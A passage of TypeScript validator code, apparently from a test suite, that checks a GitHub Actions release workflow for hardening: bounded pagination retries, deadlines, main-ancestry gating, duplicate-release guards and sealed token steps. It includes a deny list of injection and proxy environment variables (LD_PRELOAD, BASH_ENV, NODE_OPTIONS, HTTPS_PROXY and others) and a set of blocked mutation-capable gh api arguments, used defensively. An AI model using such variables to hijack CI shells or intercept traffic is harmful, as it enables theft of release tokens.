        assignment: 'POST_ASSET_PREVIOUS_INVENTORY="$POST_ASSET_INVENTORY"',
        terminal: 'if [ "$post_publish_asset_attempt" -eq 12 ]; then',
        failure: "Published asset collection did not reach a stable inventory after 12 bounded checks",
        wait: "sleep 5",
        consume: 'if [ "$POST_ASSET_COUNT" -lt 8 ]; then',
        reset: 'POST_ASSET_PREVIOUS_INVENTORY=""',
        exactLoopResets: 2
      }
    ]
  ];
  const recoveryAssetPairProblems = compoundPaginationPairProblems(prepare, {
    read: `if ! RECOVERY_ASSET_PAGES=$(gh_read api --paginate --slurp "repos/\${{ github.repository }}/releases/$RECOVERY_ID/assets?per_page=100")`,
    decode:
      "! RECOVERY_ASSETS=$(printf '%s' \"$RECOVERY_ASSET_PAGES\" | node scripts/check-release-integrity.mjs flatten-pages asset); then",
    terminal: 'if [ "$create_recovery_attempt" -eq 12 ]; then',
    failure: "Draft create asset readback remained unreadable after 12 bounded checks",
    reset: 'RECOVERY_PREVIOUS_INVENTORY=""',
    wait: "sleep 5",
    consume: "RECOVERY_STATE=$(jq"
  });
  const ambiguitySpecs: Array<[string, ReleaseTagAmbiguitySpec]> = [
    [
      prepare,
      {
        loop: "for (( create_recovery_attempt=1; create_recovery_attempt<=12; create_recovery_attempt++ )); do",
        count:
          "RECOVERY_COUNT=$(printf '%s' \"$RECOVERY_RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        guard: 'if [ "$RECOVERY_COUNT" -gt 1 ]; then',
        failure: "Draft create readback found duplicate releases for $TAG",
        projection: "RECOVERY_INVENTORY=$(printf"
      }
    ],
    [
      transaction,
      {
        loop: "for (( release_attempt=1; release_attempt<=12; release_attempt++ )); do",
        count:
          "RELEASE_COUNT=$(printf '%s' \"$RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        guard: 'if [ "$RELEASE_COUNT" -gt 1 ]; then',
        failure: "Asset phase found duplicate draft/published releases for $TAG",
        projection: "RELEASE_INVENTORY=$(printf"
      }
    ],
    [
      transaction,
      {
        loop: "for (( published_list_attempt=1; published_list_attempt<=12; published_list_attempt++ )); do",
        count:
          "RELEASE_COUNT=$(printf '%s' \"$RELEASES\" | jq --arg tag \"$TAG\" '[.[] | select(.tag_name == $tag)] | length')",
        guard: 'if [ "$RELEASE_COUNT" -gt 1 ]; then',
        failure: "Published release list contains duplicate releases for $TAG",
        projection: "PUBLISHED_INVENTORY=$(printf"
      }
    ]
  ];
  return [
    ...specs.flatMap(([source, spec]) => retryBoundPaginationPairProblems(source, spec)),
    ...fixedPointSpecs.flatMap(([source, spec]) => paginationFixedPointProblems(source, spec)),
    ...recoveryAssetPairProblems,
    ...ambiguitySpecs.flatMap(([source, spec]) => releaseTagAmbiguityProblems(source, spec))
  ];
}

function releasePollProblems(workflow: string): string[] {
  let document: YamlRecord | null = null;
  try {
    document = yamlRecord(load(workflow));
  } catch {
    return ["release.yml must be valid YAML"];
  }
  const triggerProblems = releaseTriggerProblems(workflow);
  if (triggerProblems.length > 0) return triggerProblems;
  const jobs = yamlRecord(document?.jobs);
  const legacyPublish = yamlRecord(jobs?.publish);
  const verify = yamlRecord(jobs?.verify);
  const npmPublish = yamlRecord(jobs?.npm_publish);
  const githubRelease = yamlRecord(jobs?.github_release);
  const mcpRegistry = yamlRecord(jobs?.mcp_registry);
  const splitRelease =
    legacyPublish === null && verify !== null && npmPublish !== null && githubRelease !== null && mcpRegistry !== null;
  // The npm-free release keeps exactly two jobs: `verify` assembles the handoff and `github_release`
  // publishes it. No npm publication and no MCP Registry job exists in that topology.
  const npmFreeRelease =
    legacyPublish === null && npmPublish === null && mcpRegistry === null && verify !== null && githubRelease !== null;
  const splitTopology = npmFreeRelease || splitRelease;
  const permissions = yamlRecord(document?.permissions) ?? {};
  const authorityPermissions = yamlRecord((splitTopology ? verify : legacyPublish)?.permissions) ?? {};
  if (
    splitTopology
      ? Object.keys(permissions).length !== 0 ||
        authorityPermissions.actions !== "read" ||
        authorityPermissions.contents !== "read" ||
        "checks" in authorityPermissions
      : permissions.actions !== "read" || "checks" in permissions
  ) {
    return ["release must grant read-only Actions API access for the exact-SHA MCPB artifact"];
  }
  const publish = splitTopology ? verify : legacyPublish;
  const steps = npmFreeRelease
    ? [...yamlSteps(verify), ...yamlSteps(githubRelease)]
    : splitRelease
      ? [...yamlSteps(verify), ...yamlSteps(npmPublish), ...yamlSteps(githubRelease), ...yamlSteps(mcpRegistry)]
      : yamlSteps(legacyPublish ?? {});
  const releaseTransaction = releaseTransactionFixtureBody(document);
  const deadline = namedStep(steps, "Establish global release deadline");
  const gate = namedStep(steps, "Assert tag is on main and required CI checks passed");
  const body = runBody(gate);
  const deadlineBody = runBody(deadline);
  if (
    Number(publish?.["timeout-minutes"] ?? 0) !== 240 ||
    steps[0] !== deadline ||
    steps.filter((step) => step.name === "Establish global release deadline").length !== 1 ||
    deadline?.id !== "deadline" ||
    !deadlineBody.includes("set -euo pipefail") ||
    !deadlineBody.includes("NOW=$(/bin/date +%s)") ||
    !deadlineBody.includes('[[ "$NOW" =~ ^[1-9][0-9]*$ ]]') ||
    !deadlineBody.includes('echo "epoch=$((NOW + 13800))" >> "$GITHUB_OUTPUT"') ||
    deadlineBody.includes("GITHUB_ENV") ||
    !body.includes("CI_GATE_DEADLINE=$((SECONDS + 3600))") ||
    !body.includes("gate_timeout()") ||
    !body.includes(`"$TIMEOUT_BIN" --kill-after=10s "\${limit}s" "$@"`) ||
    !body.includes('gate_timeout 20 "$GH_BIN" "$@"') ||
    !body.includes('"$TIMEOUT_BIN" --kill-after=10s 120s git fetch origin main --depth=200') ||
    !body.includes("attempt<=120") ||
    !body.includes('"$attempt" -eq 120') ||
    !body.includes("after 60 minutes")
  ) {
    return ["release polling must outlive the blocking package-consumer matrix and leave publication headroom"];
  }
  const tagSyntaxIndex = body.indexOf('[[ "$TAG" =~ ^v[0-9]+\\.[0-9]+\\.[0-9]+');
  const sourceShaIndex = body.indexOf("SHA=$(git rev-parse HEAD)", tagSyntaxIndex);
  const mainFetchIndex = body.indexOf(
    '"$TIMEOUT_BIN" --kill-after=10s 120s git fetch origin main --depth=200',
    sourceShaIndex
  );
  const ancestryIndex = body.indexOf('git merge-base --is-ancestor "$SHA" origin/main', mainFetchIndex);
  const packageVersionIndex = body.indexOf(
    "VERSION=$(/usr/bin/jq -er \\\n" +
      '  \'.version | select(type == "string" and test("^[0-9]+\\\\.[0-9]+\\\\.[0-9]+([+-][0-9A-Za-z.-]+)?$"))\' \\\n' +
      "  package.json)",
    ancestryIndex
  );
  const tagEqualityIndex = body.indexOf('[ "$TAG" != "v$VERSION" ]', packageVersionIndex);
  const assertTagIndex = body.indexOf(
    'node scripts/check-release-integrity.mjs assert-tag "$TAG" "$VERSION"',
    tagEqualityIndex
  );
  const firstRepositoryNodeIndex = body.indexOf("node scripts/");
  if (
    tagSyntaxIndex < 0 ||
    sourceShaIndex <= tagSyntaxIndex ||
    mainFetchIndex <= sourceShaIndex ||
    ancestryIndex <= mainFetchIndex ||
    packageVersionIndex <= ancestryIndex ||
    tagEqualityIndex <= packageVersionIndex ||
    assertTagIndex <= tagEqualityIndex ||
    firstRepositoryNodeIndex !== assertTagIndex
  ) {
    return ["release gate must prove main ancestry before executing repository-owned code"];
  }
  const globalReadSteps = npmFreeRelease
    ? [
        namedStep(steps, "Download exact CI-gated Basic MCPB release asset"),
        namedStep(steps, "Preflight existing GitHub release and every release asset"),
        namedStep(steps, "Prepare draft GitHub Release"),
        namedStep(steps, "Upload and publish the exact reviewed GitHub Release transaction")
      ]
    : [
        namedStep(steps, "Download exact CI-gated Basic MCPB release asset"),
        namedStep(steps, "Preflight existing GitHub release and every Basic asset before npm"),
        namedStep(
          steps,
          splitRelease
            ? "Publish exact npm tarball with Trusted Publishing or verify rerun"
            : "Publish with provenance or verify an exact prior publication"
        ),
        namedStep(steps, "Prepare draft GitHub Release"),
        namedStep(
          steps,
          splitRelease
            ? "Upload and publish the exact reviewed GitHub Release transaction"
            : "Upload Basic MCPB asset, checksum, and provenance"
        ),
        namedStep(steps, MCP_REGISTRY_STEP_NAME)
      ];
  const globalReadBodies = globalReadSteps.map((step) =>
    step?.name === "Upload Basic MCPB asset, checksum, and provenance" ||
    step?.name === "Upload and publish the exact reviewed GitHub Release transaction"
      ? releaseTransaction
      : runBody(step)
  );
  const expectedDeadlineBindings = npmFreeRelease
    ? [
        `\${{ steps.deadline.outputs.epoch }}`,
        `\${{ steps.deadline.outputs.epoch }}`,
        `\${{ needs.verify.outputs.deadline_epoch }}`,
        `\${{ needs.verify.outputs.deadline_epoch }}`
      ]
    : splitRelease
      ? [
          `\${{ steps.deadline.outputs.epoch }}`,
          `\${{ steps.deadline.outputs.epoch }}`,
          `\${{ needs.verify.outputs.deadline_epoch }}`,
          `\${{ needs.verify.outputs.deadline_epoch }}`,
          `\${{ needs.verify.outputs.deadline_epoch }}`,
          `\${{ needs.verify.outputs.deadline_epoch }}`
        ]
      : Array.from({ length: globalReadSteps.length }, () => `\${{ steps.deadline.outputs.epoch }}`);
  const ghReadMutationArgs =
    "graphql|--method|--method=*|-X*|--input|--input=*|-f*|-F*|--field|--field=*|--raw-field|--raw-field=*";
  const rawGhApiLines = workflow
    .split("\n")
    .map((line) => line.trim())
    .filter((line) => /(?:^|\$\()gh api(?:\s|$)/u.test(line));
  if (
    releaseTransaction.length === 0 ||
    globalReadSteps.some(
      (step, index) => yamlRecord(step?.env)?.RELEASE_JOB_DEADLINE_EPOCH !== expectedDeadlineBindings[index]
    ) ||
    globalReadBodies.some(
      (readBody) =>
        !readBody.includes("gh_read() {") ||
        !readBody.includes(`"\${RELEASE_JOB_DEADLINE_EPOCH:-}" =~ ^[1-9][0-9]*$`) ||
        mutationMatchCount(readBody, GH_READ_DEADLINE_GUARD) !== 1 ||
        !readBody.includes('for argument in "$@"; do') ||
        !readBody.includes(ghReadMutationArgs) ||
        !readBody.includes("gh_read rejects mutation-capable gh api arguments") ||
        !readBody.includes(`"$TIMEOUT_BIN" --kill-after=5s "\${limit}s" "$GH_BIN" "$@"`)
    ) ||
    (workflow.match(/gh_read\(\) \{/g) ?? []).length !== GH_READ_HELPER_COUNT ||
    (workflow.match(/gh_read rejects mutation-capable gh api arguments/g) ?? []).length !== GH_READ_HELPER_COUNT ||
    mutationMatchCount(workflow, ghReadMutationArgs) !== GH_READ_HELPER_COUNT ||
    (workflow.match(/gh_read api/g) ?? []).length !== GH_READ_API_CALL_COUNT ||
    workflow.includes("gh() {") ||
    workflow.includes("gh_read api --method") ||
    rawGhApiLines.length !== 0
  ) {
    return ["all post-gate GitHub reads must consume the global deadline without shadowing release writes"];
  }
  if (
    !body.includes("actions/workflows/ci.yml/runs?branch=main&event=push&head_sha=$SHA&per_page=100") ||
    !body.includes("flatten-field workflow_runs") ||
    !body.includes("CI_RUN_COUNT=$(printf") ||
    !body.includes('[ "$CI_RUN_COUNT" -gt 1 ]') ||
    !body.includes("WORKFLOW_RUN=$(printf") ||
    !body.includes("WORKFLOW_RUN_ID=$(printf") ||
    !body.includes(". <= 9007199254740991") ||
    !body.includes("actions/runs/$WORKFLOW_RUN_ID/jobs?filter=all&per_page=100") ||
    !body.includes("flatten-field jobs") ||
    !body.includes(`JSON=$(printf '%s\\n' "$JOBS" | jq -s --argjson workflow_run "$WORKFLOW_RUN"`) ||
    !body.includes('if length != 1 then error("release gate payload must be exactly one jobs list") end') ||
    !body.includes("| .[0] as $jobs") ||
    !body.includes("{workflow_run: $workflow_run, jobs: $jobs}')") ||
    body.includes('--argjson jobs "$JOBS"') ||
    !body.includes('check-release-integrity.mjs checks "$SHA"') ||
    body.includes("check-runs?") ||
    body.includes("filter=latest")
  ) {
    return ["release checks must bind exact names to one exact ci.yml main-push workflow-run all-execution view"];
  }
  const normalizedWorkflow = workflow
    .split(/\\\r?\n\s*/u)
    .join(" ")
    .split(/\s+/u)
    .join(" ");
  const paginationBinding = (
    result: string,
    pages: string,
    decoder: string,
    evaluator = "scripts/check-release-integrity.mjs"
  ) => `${result}=$(printf '%s' "$${pages}" | node ${evaluator} ${decoder})`;
  const strictPaginationBindings: Array<[string, number]> = [
    [paginationBinding("CI_RUNS", "CI_RUN_PAGES", "flatten-field workflow_runs"), 1],
    [paginationBinding("JOBS", "JOB_PAGES", "flatten-field jobs"), 2],
    [paginationBinding("RUNS", "RUN_PAGES", "flatten-field workflow_runs"), 1],
    [paginationBinding("CANDIDATE_ARTIFACTS", "ARTIFACT_PAGES", "flatten-field artifacts"), 1],
    [paginationBinding("RELEASES", "RELEASE_PAGES", "flatten-pages release"), 3],
    [paginationBinding("RELEASES", "RELEASE_PAGES", "flatten-pages release", '"$RELEASE_EVALUATOR"'), 2],
    [paginationBinding("RELEASE_ASSETS", "RELEASE_ASSET_PAGES", "flatten-pages asset"), 1],
    [paginationBinding("REMOTE_ASSETS", "ASSET_PAGES", "flatten-pages asset"), 2],
    [paginationBinding("REMOTE_ASSETS", "ASSET_PAGES", "flatten-pages asset", '"$RELEASE_EVALUATOR"'), 1],
    [paginationBinding("CURRENT_ASSETS", "CURRENT_ASSET_PAGES", "flatten-pages asset", '"$RELEASE_EVALUATOR"'), 1],
    [paginationBinding("RECOVERY_RELEASES", "RECOVERY_PAGES", "flatten-pages release"), 1],
    [paginationBinding("RECOVERY_ASSETS", "RECOVERY_ASSET_PAGES", "flatten-pages asset"), 1],
    [paginationBinding("CONFIRM_ASSETS", "CONFIRM_ASSET_PAGES", "flatten-pages asset", '"$RELEASE_EVALUATOR"'), 1],
    [paginationBinding("POST_ASSETS", "POST_ASSET_PAGES", "flatten-pages asset", '"$RELEASE_EVALUATOR"'), 1],
    [paginationBinding("FRESH_RUNS", "FRESH_RUN_PAGES", "flatten-field workflow_runs", '"$RELEASE_EVALUATOR"'), 1],
    [paginationBinding("FRESH_JOBS", "FRESH_JOB_PAGES", "flatten-field jobs", '"$RELEASE_EVALUATOR"'), 1]
  ];
  if (
    strictPaginationBindings.some(
      ([binding, expected]) => mutationMatchCount(normalizedWorkflow, binding) !== expected
    ) ||
    (workflow.match(/flatten-pages release/g) ?? []).length !== 6 ||
    (workflow.match(/flatten-pages asset/g) ?? []).length !== 8 ||
    (workflow.match(/flatten-field workflow_runs/g) ?? []).length !== 3 ||
    (workflow.match(/flatten-field jobs/g) ?? []).length !== 3 ||
    (workflow.match(/flatten-field artifacts/g) ?? []).length !== 1 ||
    (workflow.match(/--paginate --slurp/g) ?? []).length !== 19 ||
    workflow.includes("add // []") ||
    workflow.includes("[.[].workflow_runs[]]") ||
    workflow.includes("[.[].jobs[]]") ||
    workflow.includes("[.[].artifacts[]]")
  ) {
    return ["every paginated release read must use one strict collection decoder"];
  }
  const preflight = runBody(
    namedStep(
      steps,
      npmFreeRelease
        ? "Preflight existing GitHub release and every release asset"
        : "Preflight existing GitHub release and every Basic asset before npm"
    )
  );
  const prepare = runBody(namedStep(steps, "Prepare draft GitHub Release"));
  const initIndex = preflight.indexOf("RELEASE_ABSENCE_OBSERVATIONS=0");
  const loopIndex = preflight.indexOf("release_preflight_attempt<=12", initIndex);
  const refreshIndex = preflight.indexOf("if ! RELEASE_PAGES=$(gh_read api --paginate --slurp", loopIndex);
  const refreshEndpointIndex = preflight.indexOf(
    `"repos/\${{ github.repository }}/releases?per_page=100"); then`,
    refreshIndex
  );
  const failureIndex = preflight.indexOf("GitHub release preflight read failed", refreshEndpointIndex);
  const failureContinueIndex = preflight.indexOf("continue", failureIndex);
  const parseBindingIndex = preflight.indexOf("RELEASES=$(printf '%s' \"$RELEASE_PAGES\"", failureContinueIndex);
  const parseIndex = preflight.indexOf("flatten-pages release", parseBindingIndex);
  const countIndex = preflight.indexOf("RELEASE_COUNT=$(printf '%s' \"$RELEASES\"", parseIndex);
  const tagFilter = "'[.[] | select(.tag_name == $tag)] | length')";
  const tagFilterIndex = preflight.indexOf(tagFilter, countIndex);
  const duplicateGuardIndex = preflight.indexOf('if [ "$RELEASE_COUNT" -gt 1 ]; then', tagFilterIndex);
  const duplicateErrorIndex = preflight.indexOf(
    "GitHub returned duplicate draft/published releases for $TAG",
    duplicateGuardIndex
  );
  const visibleBreakIndex = preflight.indexOf('[ "$RELEASE_COUNT" -eq 1 ]; then break; fi', duplicateErrorIndex);
  const incrementIndex = preflight.indexOf(
    "RELEASE_ABSENCE_OBSERVATIONS=$((RELEASE_ABSENCE_OBSERVATIONS + 1))",
    countIndex
  );
  const readyIndex = preflight.indexOf('[ "$RELEASE_ABSENCE_OBSERVATIONS" -eq 6 ]', incrementIndex);
  const guardIndex = preflight.indexOf('[ "$RELEASE_ABSENCE_OBSERVATIONS" -ne 6 ]', readyIndex);
  const absentStateIndex = preflight.indexOf('{"release":null,"assets":[]}', guardIndex);
  if (
    mutationMatchCount(preflight, "RELEASE_ABSENCE_OBSERVATIONS=0") !== 1 ||
    mutationMatchCount(preflight, "RELEASE_ABSENCE_OBSERVATIONS=$((RELEASE_ABSENCE_OBSERVATIONS + 1))") !== 1 ||
    mutationMatchCount(preflight, "if ! RELEASE_PAGES=$(gh_read api --paginate --slurp") !== 1 ||
    !preflight.includes("sleep 5") ||
    initIndex < 0 ||
    loopIndex <= initIndex ||
    refreshIndex <= loopIndex ||
    refreshEndpointIndex <= refreshIndex ||
    failureIndex <= refreshEndpointIndex ||
    failureContinueIndex <= failureIndex ||
    parseBindingIndex <= failureContinueIndex ||
    parseIndex <= parseBindingIndex ||
    countIndex <= parseIndex ||
    tagFilterIndex <= countIndex ||
    duplicateGuardIndex <= tagFilterIndex ||
    preflight.slice(tagFilterIndex + tagFilter.length, duplicateGuardIndex).trim().length !== 0 ||
    duplicateErrorIndex <= duplicateGuardIndex ||
    visibleBreakIndex <= duplicateErrorIndex ||
    preflight.slice(tagFilterIndex + tagFilter.length, visibleBreakIndex).includes("RELEASE_COUNT=") ||
    incrementIndex <= visibleBreakIndex ||
    readyIndex <= incrementIndex ||
    guardIndex <= readyIndex ||
    absentStateIndex <= guardIndex
  ) {
    return ["release absence must require six successful strict zero observations before npm"];
  }
  const retryProblems = releasePaginationRetryProblems(body, preflight, prepare, releaseTransaction);
  if (retryProblems.length > 0) return retryProblems;
  return [];
}

function githubReleaseTransactionProblems(workflow: string, splitReleaseTransaction?: string): string[] {
  let steps: YamlRecord[];
  let releaseTransaction: string;
  let splitJobs: {
    readonly githubRelease: YamlRecord;
    readonly mcpRegistry?: YamlRecord;
    readonly npmPublish?: YamlRecord;
    readonly verify: YamlRecord;
  } | null = null;
  try {
    const document = yamlRecord(load(workflow));
    const jobs = yamlRecord(document?.jobs);
    const legacyPublish = yamlRecord(jobs?.publish);
    const verify = yamlRecord(jobs?.verify);
    const npmPublish = yamlRecord(jobs?.npm_publish);
    const githubRelease = yamlRecord(jobs?.github_release);
    const mcpRegistry = yamlRecord(jobs?.mcp_registry);
    if (
      legacyPublish === null &&
      verify !== null &&
      npmPublish !== null &&
      githubRelease !== null &&
      mcpRegistry !== null
    ) {
      splitJobs = { verify, npmPublish, githubRelease, mcpRegistry };
    } else if (
      legacyPublish === null &&
      npmPublish === null &&
      mcpRegistry === null &&
      verify !== null &&
      githubRelease !== null
    ) {
      splitJobs = { verify, githubRelease };
    }
    steps =
      splitJobs !== null
        ? [
            ...yamlSteps(splitJobs.verify),
            ...(splitJobs.npmPublish === undefined ? [] : yamlSteps(splitJobs.npmPublish)),
            ...yamlSteps(splitJobs.githubRelease),
            ...(splitJobs.mcpRegistry === undefined ? [] : yamlSteps(splitJobs.mcpRegistry))
          ]
        : yamlSteps(legacyPublish ?? {});
    const embeddedReleaseTransaction = releaseTransactionFixtureBody(document);
    if (splitJobs !== null && splitReleaseTransaction !== undefined) {
      const normalizedSplitTransaction = normalizedReleaseTransactionFixture(splitReleaseTransaction);
      if (
        normalizedSplitTransaction.length === 0 ||
        (embeddedReleaseTransaction.length > 0 && embeddedReleaseTransaction !== normalizedSplitTransaction)
      ) {
        return ["GitHub Release transaction steps must exist"];
      }
      releaseTransaction = normalizedSplitTransaction;
      if (embeddedReleaseTransaction.length === 0) {
        workflow = releaseWorkflowFixture(workflow, splitReleaseTransaction);
      }
    } else {
      releaseTransaction = embeddedReleaseTransaction;
    }
  } catch {
    return ["GitHub Release transaction workflow must parse"];
  }
  const releaseBodyStep = namedStep(steps, "Materialize bounded GitHub Release body");
  const releaseBodyRun = runBody(releaseBodyStep);
  const preflightStepName =
    splitJobs?.npmPublish === undefined && splitJobs !== null
      ? "Preflight existing GitHub release and every release asset"
      : "Preflight existing GitHub release and every Basic asset before npm";
  const preflightStep = namedStep(steps, preflightStepName);
  const preflight = runBody(preflightStep);
  const prepareStep = namedStep(steps, "Prepare draft GitHub Release");
  const prepare = runBody(prepareStep);
  const uploadStep =
    namedStep(steps, "Upload and publish the exact reviewed GitHub Release transaction") ??
    namedStep(steps, "Upload Basic MCPB asset, checksum, and provenance");
  const uploadWrapper = runBody(uploadStep);
  const upload = releaseTransaction;
  if (preflight.length === 0 || prepare.length === 0 || upload.length === 0) {
    return ["GitHub Release transaction steps must exist"];
  }

  const problems: string[] = [];
  const assignmentLineCount = (body: string, name: string) => {
    if (!/^[A-Z][A-Z0-9_]*$/u.test(name)) return 0;
    const modifierAssignment = new RegExp(
      `^(?:export|readonly|declare|typeset|local)(?:\\s+-[A-Za-z]+)*\\s+${name}=`,
      "u"
    );
    const printfAssignment = new RegExp(
      `^(?:(?:builtin|command)\\s+)?printf\\s+-v\\s+(?:["']?)${name}(?:["']?)(?:\\s|$)`,
      "u"
    );
    return body
      .split("\n")
      .map((line) => line.trim())
      .filter((line) => line.startsWith(`${name}=`) || modifierAssignment.test(line) || printfAssignment.test(line))
      .length;
  };
  const boundedBlock = (body: string, startNeedle: string, endNeedle: string) => {
    const start = body.indexOf(startNeedle);
    const end = start < 0 ? -1 : body.indexOf(endNeedle, start + startNeedle.length);
    return start >= 0 && end > start ? body.slice(start, end) : "";
  };
  const normalizedIndentedBlock = (body: string, startNeedle: string, endNeedle: string) => {
    if (mutationMatchCount(body, startNeedle) !== 1 || mutationMatchCount(body, endNeedle) !== 1) return "";
    const start = body.indexOf(startNeedle);
    const end = start < 0 ? -1 : body.indexOf(endNeedle, start + startNeedle.length);
    if (start < 0 || end <= start) return "";
    const startLine = body.lastIndexOf("\n", start) + 1;
    const endLine = body.lastIndexOf("\n", end) + 1;
    const endLineBreak = body.indexOf("\n", end);
    const endLineEnd = endLineBreak < 0 ? body.length : endLineBreak;
    const indent = body.slice(startLine, start);
    const endIndent = body.slice(endLine, end);
    const endSuffix = body.slice(end + endNeedle.length, endLineEnd);
    if (
      endLine <= startLine ||
      !/^[ \t]*$/u.test(indent) ||
      !/^[ \t]*$/u.test(endIndent) ||
      !endIndent.startsWith(indent) ||
      endSuffix.length !== 0
    ) {
      return "";
    }
    const rawBlock = body.slice(startLine, endLine);
    const lines = (rawBlock.endsWith("\n") ? rawBlock.slice(0, -1) : rawBlock).split("\n");
    if (lines.some((line) => line.length > 0 && !line.startsWith(indent))) return "";
    return lines.map((line) => (line.length > 0 ? line.slice(indent.length) : line)).join("\n");
  };
  const sha256 = (body: string) => createHash("sha256").update(body, "utf8").digest("hex");
  const clearedSecretEnv = [
    "BASH_ENV",
    "ENV",
    "SHELLOPTS",
    "PS4",
    "LD_PRELOAD",
    "LD_LIBRARY_PATH",
    "LD_AUDIT",
    "LD_DEBUG_OUTPUT",
    "LD_PROFILE",
    "GLIBC_TUNABLES",
    "TAR_OPTIONS",
    "OPENSSL_CONF",
    "NODE_DEBUG",
    "GODEBUG",
    "HTTPS_PROXY",
    "HTTP_PROXY",
    "ALL_PROXY",
    "CURL_CA_BUNDLE",
    "SSL_CERT_FILE",
    "SSL_CERT_DIR",
    "NODE_EXTRA_CA_CERTS",
    "NODE_OPTIONS"
  ];
  const githubSecretSteps = [
    "Assert tag is on main and required CI checks passed",
    "Download exact CI-gated Basic MCPB release asset",
    "Preflight existing GitHub release and every Basic asset before npm",
    "Publish with provenance or verify an exact prior publication",
    "Prepare draft GitHub Release",
    "Upload Basic MCPB asset, checksum, and provenance",
    MCP_REGISTRY_STEP_NAME
  ];
  const clearedGithubEnv = [...clearedSecretEnv, "GH_HTTP_UNIX_SOCKET"];
  const otherSecretSteps: string[] = [];
  const checkoutSteps = steps.filter(
    (step) => typeof step.uses === "string" && step.uses.startsWith("actions/checkout@")
  );
  const checkout = checkoutSteps[0];
  const githubTokenSteps = new Set(["Assert tag is on main and required CI checks passed"]);
  const freshGithubConfig =
    'GH_CONFIG_DIR=$(/usr/bin/mktemp -d "$RUNNER_TEMP/enquire-gh-config.XXXXXX")\nexport GH_CONFIG_DIR';
  const protectedShell = "/bin/bash --noprofile --norc -p -e -o pipefail {0}";
  const hasInjectedSecret = (step: YamlRecord) => {
    const env = yamlRecord(step.env);
    return (
      env !== null &&
      (("GH_TOKEN" in env && env.GH_TOKEN !== "") || ("NODE_AUTH_TOKEN" in env && env.NODE_AUTH_TOKEN !== ""))
    );
  };
  const legacySecretStepEnvIsSealed =
    [...githubSecretSteps, ...otherSecretSteps].every(
      (name) => steps.filter((step) => step.name === name).length === 1
    ) &&
    steps
      .filter(hasInjectedSecret)
      .every((step) => typeof step.name === "string" && githubSecretSteps.includes(step.name)) &&
    steps.filter(hasInjectedSecret).length === githubSecretSteps.length &&
    mutationMatchCount(workflow, `\${{ github.token }}`) === 1 &&
    mutationMatchCount(workflow, `\${{ secrets.GITHUB_TOKEN }}`) === RELEASE_SECRET_GITHUB_TOKEN_COUNT &&
    mutationMatchCount(workflow, `\${{ secrets.NPM_TOKEN }}`) === 1 &&
    checkoutSteps.length === 1 &&
    yamlRecord(checkout?.with)?.ref === `\${{ github.event.inputs.tag || github.ref }}` &&
    yamlRecord(checkout?.with)?.["fetch-depth"] === 0 &&
    yamlRecord(checkout?.with)?.["persist-credentials"] === false &&
    githubSecretSteps.every((name) => {
      const env = yamlRecord(namedStep(steps, name)?.env);
      const stepBody =
        name === "Upload Basic MCPB asset, checksum, and provenance" ? upload : runBody(namedStep(steps, name));
      const isRegistryStep = name === MCP_REGISTRY_STEP_NAME;
      const expectedPrefix =
        name === "Publish with provenance or verify an exact prior publication"
          ? `set -euo pipefail\n${LOWERCASE_PROXY_UNSET}\n${NPM_LOWERCASE_PIN_BLOCK}\n${freshGithubConfig}`
          : isRegistryStep
            ? `set -euo pipefail\n${LOWERCASE_PROXY_UNSET}\nbuiltin umask 077`
            : `set -euo pipefail\n${LOWERCASE_PROXY_UNSET}\n${freshGithubConfig}`;
      const githubConfigIsFresh = isRegistryStep
        ? mutationMatchCount(stepBody, 'GH_CONFIG_DIR="$WORK_ROOT/gh-config"') === 1 &&
          stepBody.includes('/bin/mkdir -m 0700 "$MCP_REGISTRY_HOME" "$PUBLISHER_ROOT" "$GH_CONFIG_DIR"') &&
          mutationMatchCount(stepBody, "export GH_CONFIG_DIR") === 1
        : mutationMatchCount(stepBody, freshGithubConfig) === 1;
      return (
        env?.GH_HOST === "github.com" &&
        namedStep(steps, name)?.shell === protectedShell &&
        env?.NODE_TLS_REJECT_UNAUTHORIZED === "1" &&
        env?.GH_TOKEN === (githubTokenSteps.has(name) ? `\${{ github.token }}` : `\${{ secrets.GITHUB_TOKEN }}`) &&
        clearedGithubEnv.every((key) => env?.[key] === "") &&
        githubConfigIsFresh &&
        stepBody.startsWith(expectedPrefix)
      );
    }) &&
    otherSecretSteps.every((name) => {
      const step = namedStep(steps, name);
      const env = yamlRecord(step?.env);
      return (
        step?.shell === protectedShell &&
        env?.NODE_TLS_REJECT_UNAUTHORIZED === "1" &&
        clearedSecretEnv.every((key) => env?.[key] === "")
      );
    });
  const splitTokenSteps = steps.filter(hasInjectedSecret);
  const splitTokenBodies = splitTokenSteps.map((step) => (step === uploadStep ? upload : runBody(step)));
  const npmTrustedPublishingStep = namedStep(
    steps,
    "Publish exact npm tarball with Trusted Publishing or verify rerun"
  );
  // The GitHub-only topology carries exactly six token-bearing shells (three in `verify`, three in
  // `github_release`); only the handoff download never materializes a fresh GH config directory, so
  // five of their bodies carry it and no npm publisher step may exist at all. A workflow that still
  // publishes to npm or the MCP Registry keeps the ten-step inventory, six fresh configs and the npm
  // lowercase pin block.
  const splitPublishesToNpm =
    splitJobs !== null && (splitJobs.npmPublish !== undefined || splitJobs.mcpRegistry !== undefined);
  const expectedSplitTokenStepCount = splitPublishesToNpm ? 10 : 6;
  const expectedFreshGithubConfigCount = splitPublishesToNpm ? 6 : 5;
  const npmPublisherPinIsExact = splitPublishesToNpm
    ? runBody(npmTrustedPublishingStep).includes(NPM_LOWERCASE_PIN_BLOCK)
    : npmTrustedPublishingStep === undefined;
  const splitSecretStepEnvIsSealed =
    splitJobs !== null &&
    splitTokenSteps.length === expectedSplitTokenStepCount &&
    !workflow.includes("secrets.") &&
    checkoutSteps.length === 1 &&
    yamlRecord(checkout?.with)?.ref === `\${{ github.ref }}` &&
    yamlRecord(checkout?.with)?.["fetch-depth"] === 0 &&
    yamlRecord(checkout?.with)?.["persist-credentials"] === false &&
    splitTokenSteps.every((step) => {
      const env = yamlRecord(step.env);
      return (
        step.shell === protectedShell &&
        env?.GH_TOKEN === `\${{ github.token }}` &&
        env?.BASH_ENV === "" &&
        env?.ENV === "" &&
        env?.SHELLOPTS === "" &&
        env?.PS4 === "" &&
        clearedSecretEnv.every((key) => !(key in env) || env[key] === "") &&
        (!("NODE_TLS_REJECT_UNAUTHORIZED" in env) || env.NODE_TLS_REJECT_UNAUTHORIZED === "1") &&
        env?.NODE_AUTH_TOKEN === undefined
      );
    }) &&
    splitTokenBodies.every(
